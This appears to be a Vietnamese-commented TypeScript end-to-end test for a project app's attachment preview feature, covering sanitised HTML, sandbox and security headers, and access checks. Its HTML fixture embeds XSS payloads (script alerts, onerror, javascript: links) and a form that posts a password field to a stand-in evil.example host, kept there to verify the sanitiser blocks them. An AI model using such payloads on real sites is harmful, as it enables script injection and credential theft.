// E2E TEST-284: xem trước tệp nghiệm thu mốc — previewKind trong MilestoneDto.attachments, GET /milestone-attachments/{id}/content
// (pdf inline · docx byte · html đã làm sạch / ?raw=true mã gốc · chữ thuần; ảnh / xlsx → 400; HTML > 2 MB → 400; người ngoài dự án → 404; header nosniff / no-store / CSP sandbox).
// Có BASE_URL → Chrome (thành viên dự án): chip có ô màu theo loại, bấm mở trình xem: PDF hiện trong iframe, DOCX dựng ra chữ, HTML trong iframe sandbox
// không bật alert, nút Mã nguồn hiện chữ thuần, ‹ › giữa các tệp; .xlsx vẫn là link tải về. Có NGINX_URL → /content qua nginx thật được nhúng SAMEORIGIN.
// TẠO DỮ LIỆU THẬT → CHỈ DB tạm + S3 tạm (như đầu scripts/dev/milestone-files-e2e.ts):
//   docker run -d --name e2e284-pg -e POSTGRES_USER=e2e -e POSTGRES_PASSWORD=e2e -e POSTGRES_DB=e2e -p 127.0.0.1:15484:5432 postgres:17-alpine
//   docker run -d --name e2e284-s3 -p 127.0.0.1:19484:9000 -e RUSTFS_ACCESS_KEY=e2eaccess -e RUSTFS_SECRET_KEY=e2esecret123 rustfs/rustfs
//   curl --aws-sigv4 "aws:amz:us-east-1:s3" --user e2eaccess:e2esecret123 -X PUT http://127.0.0.1:19484/e2e-files   (tạo bucket)
//   Api (từ backend/): như đầu scripts/dev/task-comment-files-e2e.ts, ASPNETCORE_URLS=http://0.0.0.0:5284, DB cổng 15484, S3__ServiceUrl=http://127.0.0.1:19484
//   (UI) Vite: cd frontend && VITE_API_TARGET=http://localhost:5284 bunx vite --port 5184
//   (nginx) web container như scripts/dev/api-gzip-e2e.ts (socat alias api → host.docker.internal:5284), NGINX_URL=http://localhost:<cổng>
//   E2E_LOCAL_DB=1 API_URL=http://localhost:5284 ADMIN_LOGIN=… ADMIN_PASSWORD=… [BASE_URL=http://localhost:5184 SHOT_DIR=/tmp NGINX_URL=…] bun scripts/dev/milestone-preview-e2e.ts
import { existsSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { totp } from './totp';

if (process.env.E2E_LOCAL_DB !== '1') throw new Error('Chỉ chạy với DB tạm: đặt E2E_LOCAL_DB=1');
const API = process.env.API_URL ?? 'http://localhost:5284';
if (!/^http:\/\/(localhost|127\.0\.0\.1)/.test(API)) throw new Error('API_URL phải là Api tạm trên máy');
const ADMIN_LOGIN = process.env.ADMIN_LOGIN!, ADMIN_PASSWORD = process.env.ADMIN_PASSWORD!;
let pass = 0, fail = 0;
const ok = (name: string, cond: boolean, extra?: unknown) => {
  cond ? pass++ : fail++;
  console.log(`${cond ? '✔' : '✘'} ${name}${!cond && extra !== undefined ? ' → ' + JSON.stringify(extra).slice(0, 600) : ''}`);
};
const KEYS_FILE = `${tmpdir()}/officehub-e2e-2fa-keys-${new URL(API).port}.json`;
const keys: Record<string, string> = existsSync(KEYS_FILE) ? JSON.parse(readFileSync(KEYS_FILE, 'utf8')) : {};
const cookieOf = (r: Response, name: string) => (r.headers.getSetCookie?.() ?? []).map((c) => c.split(';')[0]).filter((c) => c.startsWith(name + '=')).at(-1) ?? '';
const login = async (login: string, password: string): Promise<string> => {
  const r = await fetch(`${API}/api/auth/login`, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ login, password }) });
  const body = await r.json().catch(() => null) as any;
  if (r.status === 403 && body?.title === '2fa_required') {
    if (!keys[login]) throw new Error(`${login} đã bật 2FA nhưng không có khoá trong ${KEYS_FILE}`);
    const r2 = await fetch(`${API}/api/auth/login/2fa`, { method: 'POST', headers: { 'content-type': 'application/json', cookie: cookieOf(r, 'officehub.2fa') },
      body: JSON.stringify({ code: totp(keys[login]), isRecoveryCode: false, rememberMe: true }) });
    return cookieOf(r2, 'officehub.auth');
  }
  let cookie = cookieOf(r, 'officehub.auth');
  if (r.ok && body?.mustSetupTwoFactor) {
    const post = async (path: string, b: unknown) => {
      const x = await fetch(API + path, { method: 'POST', headers: { cookie, 'content-type': 'application/json' }, body: JSON.stringify(b) });
      cookie = cookieOf(x, 'officehub.auth') || cookie;
      return { status: x.status, body: await x.json().catch(() => null) as any };
    };
    const s = await post('/api/auth/2fa/setup', {});
    const e = await post('/api/auth/2fa/enable', { code: totp(s.body?.sharedKey ?? '') });
    if (e.status !== 200) throw new Error(`Không bật được 2FA cho ${login}: ${s.status} ${e.status}`);
    keys[login] = s.body.sharedKey;
    writeFileSync(KEYS_FILE, JSON.stringify(keys));
  }
  return cookie;
};
const json = async (cookie: string, method: string, path: string, body?: unknown) => {
  const r = await fetch(API + path, { method, headers: { cookie, 'content-type': 'application/json' }, body: body === undefined ? undefined : JSON.stringify(body) });
  return { status: r.status, body: await r.json().catch(() => null) as any };
};

// ---------- Tệp thử ----------
const enc = new TextEncoder();
const CRC = Array.from({ length: 256 }, (_, n) => { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; return c >>> 0; });
const crc32 = (b: Uint8Array) => { let c = 0xffffffff; for (const x of b) c = CRC[(c ^ x) & 0xff] ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0; };
/** Zip không nén (stored) — đủ cho .docx / .xlsx thử. */
const zip = (files: Record<string, string>) => {
  const parts: Uint8Array[] = [], central: Uint8Array[] = [];
  let off = 0;
  for (const [name, text] of Object.entries(files)) {
    const n = enc.encode(name), d = enc.encode(text), crc = crc32(d);
    const h = new Uint8Array(30 + n.length), v = new DataView(h.buffer);
    v.setUint32(0, 0x04034b50, true); v.setUint16(4, 20, true); v.setUint32(14, crc, true); v.setUint32(18, d.length, true); v.setUint32(22, d.length, true);
    v.setUint16(26, n.length, true); h.set(n, 30);
    const c = new Uint8Array(46 + n.length), cv = new DataView(c.buffer);
    cv.setUint32(0, 0x02014b50, true); cv.setUint16(4, 20, true); cv.setUint16(6, 20, true); cv.setUint32(16, crc, true); cv.setUint32(20, d.length, true);
    cv.setUint32(24, d.length, true); cv.setUint16(28, n.length, true); cv.setUint32(42, off, true); c.set(n, 46);
    parts.push(h, d); central.push(c); off += h.length + d.length;
  }
  const cd = central.reduce((s, c) => s + c.length, 0);
  const end = new Uint8Array(22), ev = new DataView(end.buffer);
  ev.setUint32(0, 0x06054b50, true); ev.setUint16(8, central.length, true); ev.setUint16(10, central.length, true); ev.setUint32(12, cd, true); ev.setUint32(16, off, true);
  return new Uint8Array([...parts, ...central, end].flatMap((p) => [...p]));
};
const DOCX = zip({
  '[Content_Types].xml': '<?xml version="1.0" encoding="UTF-8"?><Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="xml" ContentType="application/xml"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>',
  '_rels/.rels': '<?xml version="1.0" encoding="UTF-8"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>',
  'word/document.xml': '<?xml version="1.0" encoding="UTF-8"?><w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body>'
    + '<w:p><w:r><w:rPr><w:b/><w:sz w:val="36"/></w:rPr><w:t>BIÊN BẢN NGHIỆM THU MỐC 1</w:t></w:r></w:p>'
    + '<w:p><w:r><w:t xml:space="preserve">Hai bên xác nhận hạng mục Bàn giao MVP đã hoàn thành đúng phạm vi hợp đồng.</w:t></w:r></w:p>'
    + '<w:p><w:r><w:t>Đại diện bên A: Nguyễn Văn A — Đại diện bên B: Trần Thị B</w:t></w:r></w:p>'
    + '<w:sectPr><w:pgSz w:w="11906" w:h="16838"/><w:pgMar w:top="1134" w:right="1134" w:bottom="1134" w:left="1134"/></w:sectPr></w:body></w:document>',
});
const XLSX = zip({ '[Content_Types].xml': '<Types/>', 'xl/workbook.xml': '<workbook/>' });
/** PDF một trang có chữ (offset xref tính đúng để trình xem PDF đọc được). */
const pdf = () => {
  const objs = [
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>',
    '', '<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>',
  ];
  const stream = 'BT /F1 24 Tf 72 760 Td (BIEN BAN NGHIEM THU - MOC 1) Tj 0 -40 Td /F1 14 Tf (Ban giao MVP - khach hang da ky xac nhan.) Tj ET';
  objs[3] = `<< /Length ${stream.length} >>\nstream\n${stream}\nendstream`;
  let out = '%PDF-1.4\n';
  const offs: number[] = [];
  objs.forEach((o, i) => { offs.push(out.length); out += `${i + 1} 0 obj\n${o}\nendobj\n`; });
  const x = out.length;
  out += `xref\n0 ${objs.length + 1}\n0000000000 65535 f \n${offs.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`).join('')}`;
  out += `trailer\n<< /Size ${objs.length + 1} /Root 1 0 R >>\nstartxref\n${x}\n%%EOF\n`;
  return enc.encode(out);
};
const PDF = pdf();
const HTML_SRC = '<!doctype html><html><head><title>Email xác nhận</title><link rel="stylesheet" href="https://evil.example/a.css">'
  + '<style>body{background:url(https://evil.example/bg.png)}</style></head><body>'
  + '<h2 style="color: #1d4ed8">Xác nhận nghiệm thu</h2><p>Chào anh/chị, bên em <b>đồng ý nghiệm thu</b> mốc Bàn giao MVP.</p>'
  + '<script>alert(1)</script><img src="x" onerror="alert(2)"><img src="https://evil.example/track.gif">'
  + '<iframe src="https://evil.example/frame"></iframe><form action="https://evil.example/steal"><input name="pw" value="1"><button>Gửi</button></form>'
  + '<p><a href="https://khach.vn/xac-nhan">Link xác nhận</a> · <a href="javascript:alert(3)">bấm</a></p><table border="1"><tr><td>Hạng mục</td><td>Đạt</td></tr></table>'
  + '</body></html>';
const HTML = enc.encode(HTML_SRC);
const TXT = enc.encode('Ghi chú nghiệm thu\n- Đã chạy thử 3 ngày\n- Không lỗi chặn\n<script>alert(4)</script>\n');
const BIG_HTML = enc.encode('<p>' + 'x'.repeat(2 * 1024 * 1024) + '</p>');
const PNG_1PX = Uint8Array.from(atob('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=='), (c) => c.charCodeAt(0));
const s3url = (u: string) => u.replace(/^https:\/\/(127\.0\.0\.1|localhost)([:/])/, 'http://$1$2');

const PW = 'E2e-Local-2026';
const admin = await login(ADMIN_LOGIN, ADMIN_PASSWORD);
if (!admin) throw new Error('Không đăng nhập được admin seed');
const stamp = Date.now().toString(36).slice(-5);

// ---------- Chuẩn bị: PM, Mem (thành viên), Out (ngoài dự án); dự án + mốc ----------
const pos = (await json(admin, 'POST', '/api/org/positions', { name: `NV xem tệp ${stamp}`, level: 7, financePermissions: 0 })).body;
const dept = (await json(admin, 'POST', '/api/org/departments', { name: `Xem tệp ${stamp}`, code: `XT${stamp}` })).body;
let seq = 1;
const mkEmp = async (name: string, user: string, roles: string[]) => {
  const e = (await json(admin, 'POST', '/api/org/employees', { code: `XT${seq++}${stamp}`.slice(0, 20), fullName: name, email: `${user}@e2e.test`, phone: null,
    dateOfBirth: null, departmentId: dept, positionId: pos.id ?? pos, managerId: null, status: 'Active', joinedAt: '2026-01-05', note: null, jobTitle: null })).body.employee;
  const acc = (await json(admin, 'POST', `/api/org/employees/${e.id}/account`, { mode: 'password', roles, userName: user })).body;
  const c = await login(user, acc.tempPassword);
  await json(c, 'POST', '/api/auth/change-password', { currentPassword: acc.tempPassword, newPassword: PW });
  return { e, user, cookie: await login(user, PW) };
};
const PM = await mkEmp('Quản Lý Xem Tệp', `e2e.xt.pm.${stamp}`, ['employee', 'manager']);
const Mem = await mkEmp('Thành Viên Xem Tệp', `e2e.xt.mem.${stamp}`, ['employee']);
const Out = await mkEmp('Người Ngoài Xem Tệp', `e2e.xt.out.${stamp}`, ['employee']);
ok('3 nhân viên đăng nhập', !!PM.cookie && !!Mem.cookie && !!Out.cookie);
const pr = await json(PM.cookie, 'POST', '/api/projects', { code: `XT${stamp}`.toUpperCase(), name: `Xem tệp ${stamp}`, kind: 'Internal', sequential: false, memberIds: [Mem.e.id] });
const P = (pr.body?.id ?? pr.body) as string;
ok('Tạo dự án', !!P, pr);
const mid = (await json(PM.cookie, 'POST', `/api/projects/${P}/milestones`, { title: 'Bàn giao MVP' })).body as string;
const upload = async (fileName: string, bytes: Uint8Array): Promise<string> => {
  const t = await json(PM.cookie, 'POST', `/api/projects/milestones/${mid}/uploads`, { fileName, size: bytes.length });
  if (t.status !== 200) throw new Error(`Vé ${fileName}: ${t.status} ${JSON.stringify(t.body)}`);
  const r = await fetch(s3url(t.body.url), { method: 'PUT', headers: { 'content-type': t.body.contentType }, body: bytes });
  if (!r.ok) throw new Error(`PUT ${fileName}: ${r.status}`);
  return t.body.id;
};
const files: [string, Uint8Array][] = [
  ['Biên bản nghiệm thu.pdf', PDF], ['Biên bản ký.docx', DOCX], ['Email xác nhận.html', HTML], ['ghi-chu.txt', TXT], ['Bảng khối lượng.xlsx', XLSX], ['anh.png', PNG_1PX],
];
const ids: string[] = [];
for (const [n, b] of files) ids.push(await upload(n, b));
const att = await json(PM.cookie, 'POST', `/api/projects/milestones/${mid}/attachments`, { uploadIds: ids });
ok('Gắn 6 tệp vào mốc', att.status === 200 && att.body?.length === 6, att);

// ---------- previewKind ----------
const ms = ((await json(Mem.cookie, 'GET', `/api/projects/${P}`)).body?.milestones as any[]).find((m) => m.id === mid);
const kinds = Object.fromEntries((ms.attachments as any[]).map((a) => [a.fileName, a.previewKind]));
ok('previewKind: pdf / docx / html / text / none (xlsx) / image', kinds['Biên bản nghiệm thu.pdf'] === 'pdf' && kinds['Biên bản ký.docx'] === 'docx'
  && kinds['Email xác nhận.html'] === 'html' && kinds['ghi-chu.txt'] === 'text' && kinds['Bảng khối lượng.xlsx'] === 'none' && kinds['anh.png'] === 'image', kinds);
const byName = (n: string) => (ms.attachments as any[]).find((a) => a.fileName === n).id as string;
const info = await json(Mem.cookie, 'GET', `/api/projects/milestone-attachments/${byName('Email xác nhận.html')}`);
ok('GET /milestone-attachments/{id} có previewKind', info.status === 200 && info.body?.previewKind === 'html', info.body);

// ---------- /content ----------
const content = (id: string, cookie = Mem.cookie, q = '') => fetch(`${API}/api/projects/milestone-attachments/${id}/content${q}`, { headers: { cookie } });
const rPdf = await content(byName('Biên bản nghiệm thu.pdf'));
const pdfBytes = new Uint8Array(await rPdf.arrayBuffer());
ok('PDF → 200 application/pdf, inline, đúng byte', rPdf.status === 200 && rPdf.headers.get('content-type') === 'application/pdf'
  && (rPdf.headers.get('content-disposition') ?? '').startsWith('inline') && pdfBytes.length === PDF.length, [rPdf.status, rPdf.headers.get('content-type'), rPdf.headers.get('content-disposition')]);
ok('PDF: tên tiếng Việt trong filename*', (rPdf.headers.get('content-disposition') ?? '').includes("filename*=UTF-8''Bi%C3%AAn"), rPdf.headers.get('content-disposition'));
ok('PDF: nosniff + no-store, KHÔNG CSP sandbox (Chrome chặn trình xem PDF trong sandbox)', rPdf.headers.get('x-content-type-options') === 'nosniff'
  && (rPdf.headers.get('cache-control') ?? '').includes('no-store') && !(rPdf.headers.get('content-security-policy') ?? '').includes('sandbox'));
const rDocx = await content(byName('Biên bản ký.docx'));
const docxBytes = new Uint8Array(await rDocx.arrayBuffer());
ok('DOCX → 200 octet-stream, đúng byte, CSP sandbox', rDocx.status === 200 && rDocx.headers.get('content-type') === 'application/octet-stream'
  && docxBytes.length === DOCX.length && rDocx.headers.get('content-security-policy') === 'sandbox', [rDocx.status, rDocx.headers.get('content-type')]);
const rHtml = await content(byName('Email xác nhận.html'));
const clean = await rHtml.text();
ok('HTML → 200 text/plain (không bao giờ text/html), nosniff, CSP sandbox', rHtml.status === 200 && (rHtml.headers.get('content-type') ?? '').startsWith('text/plain')
  && rHtml.headers.get('x-content-type-options') === 'nosniff' && rHtml.headers.get('content-security-policy') === 'sandbox', rHtml.headers.get('content-type'));
ok('HTML đã làm sạch: không script / onerror / iframe / form / input / link / style / URL ngoài / javascript:',
  !/<script|onerror|<iframe|<form|<input|<link|<style|evil\.example|javascript:|alert\(/i.test(clean), clean);
ok('HTML đã làm sạch: giữ chữ, định dạng, bảng; link mất href, giữ địa chỉ ở title',
  clean.includes('đồng ý nghiệm thu') && clean.includes('<table') && clean.includes('Link xác nhận') && !clean.includes('href') && clean.includes('title="https://khach.vn/xac-nhan"'), clean);
const removedHdr = Number(rHtml.headers.get('x-preview-removed'));
ok('HTML: header X-Preview-Removed = số mục đã bỏ (> 5), ảnh ngoài thành ô "đã chặn"', removedHdr > 5 && (clean.match(/data-blocked="img"/g) ?? []).length === 2 && clean.includes('từ ngoài — đã chặn'), [removedHdr, clean]);
const raw = await (await content(byName('Email xác nhận.html'), Mem.cookie, '?raw=true')).text();
ok('HTML ?raw=true → mã gốc (có <script>) dạng chữ thuần', raw === HTML_SRC);
const rTxt = await content(byName('ghi-chu.txt'));
ok('TXT → 200 text/plain, đúng chữ', rTxt.status === 200 && (rTxt.headers.get('content-type') ?? '').startsWith('text/plain') && (await rTxt.text()).includes('Không lỗi chặn'));
const rX = await content(byName('Bảng khối lượng.xlsx'));
ok('XLSX (none) → 400', rX.status === 400, rX.status);
ok('Ảnh → 400 (dùng /preview)', (await content(byName('anh.png'))).status === 400);
ok('Người ngoài dự án → 404', (await content(byName('Biên bản nghiệm thu.pdf'), Out.cookie)).status === 404);
ok('Không đăng nhập → 401', (await fetch(`${API}/api/projects/milestone-attachments/${byName('ghi-chu.txt')}/content`)).status === 401);
ok('Tệp không tồn tại → 404', (await content(crypto.randomUUID())).status === 404);
const bigTicket = await upload('to-qua.html', BIG_HTML);
const bigId = ((await json(PM.cookie, 'POST', `/api/projects/milestones/${mid}/attachments`, { uploadIds: [bigTicket] })).body as any[]).find((a) => a.fileName === 'to-qua.html').id as string;
const rBig = await content(bigId);
const bigBody = await rBig.json().catch(() => null) as any;
ok('HTML > 2 MB → 400 "Tệp quá lớn để xem trước — tải về"', rBig.status === 400 && bigBody?.detail === 'Tệp quá lớn để xem trước — tải về', [rBig.status, bigBody]);
await json(PM.cookie, 'DELETE', `/api/projects/milestone-attachments/${bigId}`);

// ---------- nginx thật: /content nhúng được cùng domain, API khác vẫn DENY ----------
if (process.env.NGINX_URL) {
  const N = process.env.NGINX_URL;
  const n1 = await fetch(`${N}/api/projects/milestone-attachments/${byName('Biên bản nghiệm thu.pdf')}/content`, { headers: { cookie: Mem.cookie } });
  ok('nginx /content: 200 PDF, X-Frame-Options SAMEORIGIN, frame-ancestors \'self\'', n1.status === 200 && n1.headers.get('x-frame-options') === 'SAMEORIGIN'
    && (n1.headers.get('content-security-policy') ?? '').includes("frame-ancestors 'self'"), [n1.status, n1.headers.get('x-frame-options'), n1.headers.get('content-security-policy')]);
  const n2 = await fetch(`${N}/api/projects/milestone-attachments/${byName('Email xác nhận.html')}/content`, { headers: { cookie: Mem.cookie } });
  ok('nginx /content HTML: giữ CSP sandbox của Api', (n2.headers.get('content-security-policy') ?? '').includes('sandbox'), n2.headers.get('content-security-policy'));
  const n3 = await fetch(`${N}/api/projects/milestone-attachments/${byName('Biên bản nghiệm thu.pdf')}`, { headers: { cookie: Mem.cookie } });
  ok('nginx API khác: vẫn X-Frame-Options DENY', n3.headers.get('x-frame-options') === 'DENY', n3.headers.get('x-frame-options'));
}

// ---------- Chrome: thành viên mở trình xem ----------
if (process.env.BASE_URL) {
  const { launch } = await import('./cdp');
  const shotDir = process.env.SHOT_DIR ?? tmpdir();
  const b = await launch(Number(process.env.CDP_PORT ?? 9284), `${tmpdir()}/e2e284-chrome-${stamp}`, 1280, 860);
  const dialogs: string[] = [];
  b.on('Page.javascriptDialogOpening', (p) => { dialogs.push(p.message); void b.send('Page.handleJavaScriptDialog', { accept: true }); });
  try {
    ok('Chrome đăng nhập thành viên', (await b.login(Mem.user, PW)) === 200);
    await b.go(`${process.env.BASE_URL}/projects/${P}?tab=milestones`, 4000);
    const chips = await b.evalJs(`[...document.querySelectorAll('[data-testid=milestone-file]')].map(x => ({ tag: x.tagName, kind: x.dataset.preview, text: x.textContent }))`) as any[];
    ok('5 chip tệp (ảnh là ô thu nhỏ): PDF / DOCX / HTML / TXT là nút xem, XLSX là link tải', chips.length === 5
      && chips.filter((c) => c.tag === 'BUTTON').length === 4 && chips.find((c) => c.kind === 'none')?.tag === 'A', chips);
    ok('Ô loại tệp: PDF / DOC / HTML / TXT / XLSX', ['PDF', 'DOC', 'HTML', 'TXT', 'XLSX'].every((l, i) => chips[i]?.text.startsWith(l)), chips.map((c) => c.text));
    await b.shot(`${shotDir}/test-284-chip.png`);
    const open = (kind: string) => b.evalJs(`document.querySelector('[data-testid=milestone-file][data-preview=${kind}]').click()`);
    await open('pdf');
    await b.sleep(3000);
    const pdfState = await b.evalJs(`(() => { const f = document.querySelector('[data-testid=file-viewer-pdf]'); return { src: f?.getAttribute('src'), counter: document.querySelector('[data-testid=file-viewer-counter]')?.textContent,
      open: document.querySelector('[data-testid=file-viewer-open]')?.getAttribute('href'), name: document.querySelector('[data-testid=file-viewer-filename]')?.textContent,
      loading: !!document.querySelector('[data-testid=file-viewer-loading]') }; })()`) as any;
    ok('PDF: iframe trỏ /content, "Tệp 1 / 4", nút Mở tab mới, hết khung chờ', pdfState.src?.endsWith('/content') && pdfState.counter === 'Tệp 1 / 4'
      && pdfState.open === pdfState.src && pdfState.name === 'Biên bản nghiệm thu.pdf' && !pdfState.loading, pdfState);
    await b.shot(`${shotDir}/test-284-pdf.png`);
    await b.evalJs(`document.querySelector('[data-testid=file-viewer-next]').click()`);
    await b.sleep(3500);
    const docx = await b.evalJs(`(() => ({ text: document.querySelector('[data-testid=file-viewer-docx] section.docx')?.textContent ?? '', notice: document.querySelector('[data-testid=file-viewer-notice]')?.textContent ?? '',
      counter: document.querySelector('[data-testid=file-viewer-counter]')?.textContent, err: document.querySelector('[data-testid=file-viewer-error]')?.textContent ?? null }))()`) as any;
    ok('DOCX: dựng ra chữ của biên bản + dải "Bản xem gần đúng", Tệp 2 / 4', docx.text.includes('BIÊN BẢN NGHIỆM THU MỐC 1') && docx.text.includes('Trần Thị B')
      && docx.notice.includes('Bản xem gần đúng') && docx.counter === 'Tệp 2 / 4', docx);
    await b.shot(`${shotDir}/test-284-docx.png`);
    await b.evalJs(`document.querySelector('[data-testid=file-viewer-next]').click()`);
    await b.sleep(2500);
    const html = await b.evalJs(`(() => { const f = document.querySelector('[data-testid=file-viewer-html]'); return { sandbox: f?.getAttribute('sandbox'), srcdoc: f?.getAttribute('srcdoc') ?? '',
      notice: document.querySelector('[data-testid=file-viewer-notice]')?.textContent ?? '' }; })()`) as any;
    ok('HTML: iframe sandbox="" (không allow-scripts / same-origin), srcdoc có CSP default-src \'none\', không script', html.sandbox === ''
      && html.srcdoc.includes("default-src 'none'") && !/<script|onerror/i.test(html.srcdoc) && html.srcdoc.includes('đồng ý nghiệm thu'), html);
    ok('HTML: dải "Chế độ an toàn … (N mục)" + ô ảnh đã chặn trong khung', html.notice.includes('Chế độ an toàn') && html.notice.includes(`(${removedHdr} mục)`) && html.srcdoc.includes('đã chặn'), html.notice);
    ok('HTML: không bật alert', dialogs.length === 0, dialogs);
    await b.shot(`${shotDir}/test-284-html.png`);
    await b.evalJs(`document.querySelector('[data-testid=file-viewer-html-source]').click()`);
    await b.sleep(1500);
    const src = await b.evalJs(`document.querySelector('[data-testid=file-viewer-html-raw]')?.textContent ?? ''`) as string;
    ok('Mã nguồn: hiện mã gốc dạng chữ thuần (<script> là chữ, không chạy)', src.includes('<script>alert(1)</script>') && dialogs.length === 0, src.slice(0, 200));
    await b.shot(`${shotDir}/test-284-html-source.png`);
    await b.evalJs(`document.querySelector('[data-testid=file-viewer-next]').click()`);
    await b.sleep(1500);
    const txt = await b.evalJs(`document.querySelector('[data-testid=file-viewer-text]')?.textContent ?? ''`) as string;
    ok('TXT: <pre> chữ thuần, Tệp 4 / 4', txt.includes('Đã chạy thử 3 ngày') && txt.includes('<script>alert(4)</script>'), txt);
    await b.evalJs(`document.querySelector('[data-testid=file-viewer-next]').click()`);
    await b.sleep(1000);
    ok('‹ › vòng lại tệp đầu', (await b.evalJs(`document.querySelector('[data-testid=file-viewer-counter]')?.textContent`)) === 'Tệp 1 / 4');
    await b.send('Input.dispatchKeyEvent', { type: 'keyDown', key: 'Escape', code: 'Escape', windowsVirtualKeyCode: 27 });
    await b.send('Input.dispatchKeyEvent', { type: 'keyUp', key: 'Escape', code: 'Escape', windowsVirtualKeyCode: 27 });
    await b.sleep(800);
    ok('Esc đóng trình xem', (await b.evalJs(`!!document.querySelector('[data-testid=file-viewer]')`)) === false);
    const xl = await b.evalJs(`(() => { const a = document.querySelector('[data-testid=milestone-file][data-preview=none]'); return { download: a?.getAttribute('download'), href: a?.getAttribute('href') ?? '' }; })()`) as any;
    ok('.xlsx bấm vẫn tải về (link có download, trỏ S3)', xl.download === 'Bảng khối lượng.xlsx' && !xl.href.includes('/content'), xl);
    // Trạng thái lỗi (link hết hạn / mạng lỗi): chặn /content → mở tệp chữ → "Không xem trước được tệp" + Thử lại + Tải về
    await b.send('Network.enable');
    await b.send('Network.setBlockedURLs', { urls: ['*/content*'] });
    await open('text');
    await b.sleep(2500);
    const errState = await b.evalJs(`document.querySelector('[data-testid=file-viewer-error]')?.textContent ?? ''`) as string;
    ok('Lỗi tải: "Không xem trước được tệp" + Thử lại + Tải về', errState.includes('Không xem trước được tệp') && errState.includes('Thử lại') && errState.includes('Tải về'), errState);
    await b.shot(`${shotDir}/test-284-loi.png`);
    await b.send('Network.setBlockedURLs', { urls: [] });
    await b.evalJs(`[...document.querySelectorAll('[data-testid=file-viewer-error] button')].find(x => x.textContent.includes('Thử lại')).click()`);
    await b.sleep(2000);
    ok('Thử lại sau khi mạng có lại → hiện chữ', ((await b.evalJs(`document.querySelector('[data-testid=file-viewer-text]')?.textContent ?? ''`)) as string).includes('Đã chạy thử 3 ngày'));
    ok('Không bật alert trong cả phiên', dialogs.length === 0, dialogs);
    const jsErr = b.errors.filter((e) => !/negotiation|start the connection|502|ERR_BLOCKED_BY_CLIENT|Failed to fetch/.test(e)); // chặn /content cố ý ở bước lỗi
    ok('Không lỗi JS', jsErr.length === 0, jsErr);
  } finally { b.close(); }
}

console.log(`\n${pass}/${pass + fail} đạt`);
process.exit(fail ? 1 : 0);
